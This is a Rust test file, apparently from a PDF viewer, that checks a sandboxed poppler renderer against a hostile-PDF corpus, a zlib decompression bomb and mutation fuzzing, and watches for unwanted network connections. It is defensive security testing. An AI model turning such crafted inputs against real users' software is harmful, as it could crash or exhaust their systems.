    let dir = PathBuf::from(env!("CARGO_TARGET_TMPDIR")).join("hostil");
    std::fs::create_dir_all(&dir).expect("pasta");
    let caminho = dir.join(format!("{}.pdf", caso.nome));
    std::fs::write(&caminho, &caso.pdf).expect("gravar PDF");
    let arquivo = std::fs::File::open(&caminho).expect("abrir PDF");

    let inicio = Instant::now();
    let (canal, filho) = iniciar();
    let processo = filho.as_handle().try_clone_to_owned().expect("handle");
    let numero = transporte::duplicar_para(
        processo.as_handle(),
        arquivo.as_handle(),
        transporte::ACESSO_LEITURA_ARQUIVO,
    )
    .expect("entregar PDF");
    drop(arquivo);

    let (tx, rx) = mpsc::channel();
    let trabalho = std::thread::spawn(move || {
        let roteiro: Vec<(&'static str, Pedido)> = vec![
            ("abrir", Pedido::Abrir { senha: None }),
            (
                "tamanho",
                Pedido::Tamanho {
                    pagina: 0,
                    escala: 1.0,
                },
            ),
            (
                "página",
                Pedido::Renderizar {
                    pagina: 0,
                    escala: 1.0,
                },
            ),
            (
                "impressão 300dpi",
                Pedido::Renderizar {
                    pagina: 0,
                    escala: 300.0 / 72.0,
                },
            ),
            (
                "miniatura",
                Pedido::Miniatura {
                    pagina: 0,
                    largura: 160,
                },
            ),
            (
                "tile",
                Pedido::Tile {
                    pagina: 0,
                    escala: 2.0,
                    x: 512,
                    y: 512,
                    largura: 512,
                    altura: 512,
                },
            ),
            (
                "buscar",
                Pedido::Buscar {
                    pagina: 0,
                    termo: "a".into(),
                },
            ),
            (
                "selecionar",
                Pedido::SelecionarTexto {
                    pagina: 0,
                    x1_pt: 0.0,
                    y1_pt: 0.0,
                    x2_pt: 612.0,
                    y2_pt: 792.0,
                },
            ),
        ];
        for (i, (nome, pedido)) in roteiro.into_iter().enumerate() {
            let anexo = (i == 0).then_some(numero);
            let r = trocar(&canal, &processo, i as u32 + 1, &pedido, anexo);
            let fim = r.is_err() || (i == 0 && r.as_ref().is_ok_and(|s| s.starts_with("erro")));
            if tx.send((nome, r)).is_err() || fim {
                return;
            }
        }
    });
    let mut passos = Vec::new();
    let limite = inicio + PRAZO;
    let mut estourou_prazo = false;
    loop {
        let resta = limite.saturating_duration_since(Instant::now());
        match rx.recv_timeout(resta) {
            Ok(p) => passos.push(p),
            Err(mpsc::RecvTimeoutError::Disconnected) => break,
            Err(mpsc::RecvTimeoutError::Timeout) => {
                estourou_prazo = true;
                break;
            }
        }
    }
    // Se morreu sozinho, o código de saída diz como (ex.: 0xC00000FD = estouro de pilha).
    let mut filho = filho;
    if passos
        .last()
        .is_some_and(|(_, p)| p.as_ref().is_err_and(|e| e.starts_with("morreu")))
        && let Ok(codigo) = filho.wait()
    {
        passos.push(("saída", Ok(format!("0x{codigo:08X}"))));
    }
    // Encerrar o job tem de destravar o fio que espera a resposta.
    drop(filho);
    let destravou = {
        let fim = Instant::now() + Duration::from_secs(10);
        while !trabalho.is_finished() && Instant::now() < fim {
            std::thread::sleep(Duration::from_millis(20));
        }
        trabalho.is_finished()
    };
    assert!(
        destravou,
        "{}: encerrar o renderizador não destravou quem esperava a resposta",
        caso.nome
    );
    Resultado {
        passos,
        tempo: inicio.elapsed(),
        estourou_prazo,
    }
}

#[test]
fn corpus_hostil_no_renderizador_confinado() {
    let escuta = TcpListener::bind("127.0.0.1:0").expect("escutar");
    escuta.set_nonblocking(true).expect("não bloqueante");
    let porta = escuta.local_addr().expect("porta").port();
    let smb = TcpListener::bind("127.0.0.1:445").ok();
    if let Some(s) = &smb {
        s.set_nonblocking(true).expect("não bloqueante");
    }
    let filtro = std::env::var("CPS_HOSTIL").unwrap_or_default();

    let mut problemas = Vec::new();
    eprintln!("\n{:<38} {:>7}  passos", "caso", "tempo");
    for caso in casos(porta)
        .into_iter()
        .filter(|c| c.nome.contains(&filtro))
    {
        let r = rodar(&caso);
        let resumo: Vec<String> = r
            .passos
            .iter()
            .map(|(n, p)| match p {
                Ok(s) => format!("{n}: {s}"),
                Err(e) => format!("{n}: ✗ {e}"),
            })
            .collect();
        eprintln!(
            "{:<38} {:>5.1} s  {}{}",
            caso.nome,
            r.tempo.as_secs_f64(),
            resumo.join(" | "),
            if r.estourou_prazo {
                " | ⏱ prazo estourado (encerrado)"
            } else {
                ""
            }
        );
        for (_, p) in &r.passos {
            if let Err(e) = p
                && !e.starts_with("morreu")
            {
                problemas.push(format!("{}: resposta inválida aceita? {e}", caso.nome));
            }
        }
        if let (Some(esperado), Some((_, Ok(aberto)))) = (caso.javascript, r.passos.first())
            && aberto.contains("pág")
            && !aberto.contains(&format!("js={esperado},"))
        {
            problemas.push(format!(
                "{}: detecção de JavaScript errada ({aberto})",
                caso.nome
            ));
        }
        // Anexo (inclusive preso a anotação) e mídia têm de chegar ao aviso da GUI.
        if let Some((_, Ok(aberto))) = r.passos.first() {
            let anexo_ok = !caso.nome.starts_with("anexo-") || !aberto.contains("anexos=0,");
            let midia_ok = !caso.nome.starts_with("video-") || aberto.contains("midia=true");
            if !(anexo_ok && midia_ok) {
                problemas.push(format!("{}: aviso não detectado ({aberto})", caso.nome));
            }
        }
        for (nome, l) in [("http/webdav", Some(&escuta)), ("smb 445", smb.as_ref())] {
            if let Some(l) = l
                && l.accept().is_ok()
            {
                problemas.push(format!("{}: CONEXÃO DE REDE ({nome})", caso.nome));
            }
        }
    }
    assert!(problemas.is_empty(), "problemas:\n{}", problemas.join("\n"));
}

#[test]
fn bomba_zlib_e_valida() {
    let comprimido = bomba_zlib(1000);
    let saida = miniz_oxide::inflate::decompress_to_vec_zlib(&comprimido).expect("zlib válido");
    assert_eq!(saida.len(), 258_001);
    assert!(saida.iter().all(|&b| b == 0));
}

// ---------------------------------------------------------------- mutações

/// Gerador pequeno e reproduzível (xorshift64*).
struct Sorte(u64);

impl Sorte {
    fn ate(&mut self, n: usize) -> usize {
        self.0 ^= self.0 >> 12;
        self.0 ^= self.0 << 25;
        self.0 ^= self.0 >> 27;
        (self.0.wrapping_mul(0x2545_F491_4F6C_DD1D) >> 33) as usize % n.max(1)
    }
}

/// De 1 a 6 mudanças: byte trocado, número trocado por um valor-limite, trecho repetido, apagado
/// ou trazido de outro documento.
fn mutar(base: &[u8], outro: &[u8], sorte: &mut Sorte) -> Vec<u8> {
    let enorme = "9".repeat(400);
    let limites = [
        "0",
        "-1",
        "1",
        "255",
        "65535",
        "65536",
        "2147483647",
        "-2147483648",
        "4294967295",
        "9223372036854775807",
        "0.0000001",
        "-0.0",
        "1000000",
        &enorme,
    ];
    let mut v = base.to_vec();
    for _ in 0..=sorte.ate(6) {
        if v.is_empty() {
            break;
        }
        let i = sorte.ate(v.len());
        let fim = (i + 1 + sorte.ate(64)).min(v.len());
        match sorte.ate(6) {
            0 => v[i] ^= 1 << sorte.ate(8),
            1 => v[i] = sorte.ate(256) as u8,
            2 => {
                if let Some(d) = v[i..].iter().position(u8::is_ascii_digit) {
                    let a = i + d;
                    let b = v[a..]
                        .iter()
                        .position(|c| !c.is_ascii_digit())
                        .map_or(v.len(), |n| a + n);
                    v.splice(a..b, limites[sorte.ate(limites.len())].bytes());
                }
            }
            3 => {
                let trecho = v[i..fim].to_vec();
                v.splice(i..i, trecho);
            }
            4 => {
                v.drain(i..fim);
            }
            _ => {
                let a = sorte.ate(outro.len());
                let b = (a + 1 + sorte.ate(256)).min(outro.len());
                v.splice(i..fim, outro[a..b].iter().copied());
            }
        }
    }
    v
}

/// Um renderizador reaproveitado por vários documentos, com um vigia que o encerra se um passar do
/// prazo.
struct Alvo {
    canal: transporte::Canal,
    filho: confinamento::windows::Processo,
    processo: OwnedHandle,
}

impl Alvo {
    fn novo() -> Alvo {
        let (canal, filho) = iniciar();
        let processo = filho.as_handle().try_clone_to_owned().expect("handle");
        Alvo {
            canal,
            filho,
            processo,
        }
    }

    /// `Ok(true)` = abriu; `Err` = morreu, estourou o prazo ou respondeu algo inválido.
    fn rodar(&self, arquivo: &std::path::Path, senha: Option<&str>) -> Result<bool, String> {
        const PRAZO_DOC: Duration = Duration::from_secs(8);
        let pdf = std::fs::File::open(arquivo).expect("abrir PDF");
        let numero = transporte::duplicar_para(
            self.processo.as_handle(),
            pdf.as_handle(),
            transporte::ACESSO_LEITURA_ARQUIVO,
        )
        .map_err(|e| format!("morreu antes ({e})"))?;
        let (pronto, espera) = mpsc::channel::<()>();
        std::thread::scope(|e| {
            let vigia = e.spawn(move || {
                if espera.recv_timeout(PRAZO_DOC) == Err(mpsc::RecvTimeoutError::Timeout) {
                    use std::os::windows::io::AsRawHandle;
                    // SAFETY: processo que este teste criou; handle válido durante o escopo.
                    unsafe {
                        windows_sys::Win32::System::Threading::TerminateProcess(
                            self.processo.as_raw_handle(),
                            CODIGO_PRAZO,
                        )
                    };
                }
            });
            let abrir = Pedido::Abrir {
                senha: senha.map(|s| protocolo::Senha::nova(s.to_owned())),
            };
            let tudo = || -> Result<bool, String> {
                let r = trocar(&self.canal, &self.processo, 1, &abrir, Some(numero))?;
                if r.starts_with("erro") {
                    return Ok(false);
                }
                for (i, p) in [
                    Pedido::Renderizar {
                        pagina: 0,
                        escala: 1.0,
                    },
                    Pedido::Miniatura {
                        pagina: 0,
                        largura: 160,
                    },
                    Pedido::Buscar {
                        pagina: 0,
                        termo: "a".into(),
                    },
                    Pedido::SelecionarTexto {
                        pagina: 0,
                        x1_pt: 0.0,
                        y1_pt: 0.0,
                        x2_pt: 612.0,
                        y2_pt: 792.0,
                    },
                ]
                .iter()
                .enumerate()
                {
                    trocar(&self.canal, &self.processo, i as u32 + 2, p, None)?;
                }
                Ok(true)
            };
            let r = tudo();
            drop(pronto);
            vigia.join().expect("vigia");
            r
        })
    }
}

const CODIGO_PRAZO: u32 = 0x5052_4153;

/// Fuzzing por mutação do poppler **confinado**. Fora da suíte normal (é longo e aleatório):
/// `CPS_MUTACOES_S=60 cargo test -p render --test hostil_windows mutacoes -- --ignored --nocapture`.
/// Morte do renderizador é falha do poppler contida pelo confinamento: conta, guarda o PDF em
/// `target/tmp/mutacoes` e não reprova. Reprova resposta que a GUI não deveria aceitar.
#[test]
#[ignore = "longo; ver o comentário"]
fn mutacoes_no_renderizador_confinado() {
    let numero = |k: &str, padrao: u64| {
        std::env::var(k)
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(padrao)
    };
    let duracao = Duration::from_secs(numero("CPS_MUTACOES_S", 60));
    let semente = numero("CPS_MUTACOES_SEMENTE", 1);
    let dir = PathBuf::from(env!("CARGO_TARGET_TMPDIR")).join("mutacoes");
    std::fs::create_dir_all(&dir).expect("pasta");

    let mut sementes: Vec<(String, Vec<u8>, Option<&str>)> = casos(9)
        .into_iter()
        .filter(|c| c.pdf.len() < 64 * 1024)
        .map(|c| (c.nome.to_owned(), c.pdf, None))
        .collect();
    let dados = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/dados");
    for (nome, senha) in [
        ("senha-aes256.pdf", "señha-çÃo 9"),
        ("senha-aes128.pdf", "abc123"),
        ("senha-rc4.pdf", "abc123"),
    ] {
        let pdf = std::fs::read(dados.join(nome)).expect("PDF de teste");
        sementes.push((nome.to_owned(), pdf, Some(senha)));
    }
    // Semente que já mata ou trava sozinha só repetiria a mesma falha.
    let prova = dir.join("semente.pdf");
    sementes.retain(|(nome, pdf, senha)| {
        std::fs::write(&prova, pdf).expect("gravar");
        let inicio = Instant::now();
        let r = Alvo::novo().rodar(&prova, *senha);
        let serve = r.is_ok() && inicio.elapsed() < Duration::from_secs(2);
        if !serve {
            eprintln!("semente fora: {nome} ({r:?}, {:.1?})", inicio.elapsed());
        }
        serve
    });

    let mortes = std::sync::Mutex::new(std::collections::BTreeMap::<String, u32>::new());
    let invalidas = std::sync::Mutex::new(Vec::new());
    let (total, abertos) = (
        std::sync::atomic::AtomicU64::new(0),
        std::sync::atomic::AtomicU64::new(0),
    );
    let trinco = std::sync::Mutex::new(());
    let inicio = Instant::now();
    std::thread::scope(|e| {
        for fio in 0..4u64 {
            let (sementes, mortes, invalidas, dir) = (&sementes, &mortes, &invalidas, &dir);
            let (total, abertos, trinco) = (&total, &abertos, &trinco);
            e.spawn(move || {
                use std::sync::atomic::Ordering::Relaxed;
                let novo = || {
                    let _vez = trinco.lock().unwrap();
                    Alvo::novo()
                };
                let mut sorte = Sorte((semente * 4 + fio + 1).wrapping_mul(0x9E37_79B9_7F4A_7C15));
                let arquivo = dir.join(format!("atual-{fio}.pdf"));
                let mut alvo = novo();
                let mut usos = 0;
                while inicio.elapsed() < duracao {
                    let (nome, base, senha) = &sementes[sorte.ate(sementes.len())];
                    let outro = &sementes[sorte.ate(sementes.len())].1;
                    let pdf = mutar(base, outro, &mut sorte);
                    std::fs::write(&arquivo, &pdf).expect("gravar");
                    let n = total.fetch_add(1, Relaxed);
                    usos += 1;
                    match alvo.rodar(&arquivo, *senha) {
                        Ok(abriu) => {
                            abertos.fetch_add(u64::from(abriu), Relaxed);
                            if usos < 200 {
                                continue;
                            }
                        }
                        Err(e) if e.starts_with("morreu") || e.starts_with("enviar") => {
                            let codigo = alvo.filho.wait().unwrap_or(0);
                            let chave = if codigo == CODIGO_PRAZO {
                                "prazo".to_owned()
                            } else {
                                format!("0x{codigo:08X}")
                            };
                            let guardado = dir.join(format!("{chave}-{semente}-{n}-{nome}.pdf"));
                            std::fs::write(guardado, &pdf).expect("guardar");
                            *mortes.lock().unwrap().entry(chave).or_default() += 1;
                        }
                        Err(e) => invalidas.lock().unwrap().push(format!("{nome} #{n}: {e}")),
                    }
                    alvo = novo();
                    usos = 0;
                }
            });
        }
    });
    let mortes = mortes.into_inner().unwrap();
    let invalidas = invalidas.into_inner().unwrap();
    eprintln!(
        "{} documentos de {} sementes, {} abriram; mortes: {mortes:?}; respostas inválidas: {}",
        total.into_inner(),
        sementes.len(),
        abertos.into_inner(),
        invalidas.len()
    );
    assert!(invalidas.is_empty(), "{}", invalidas.join("\n"));
}
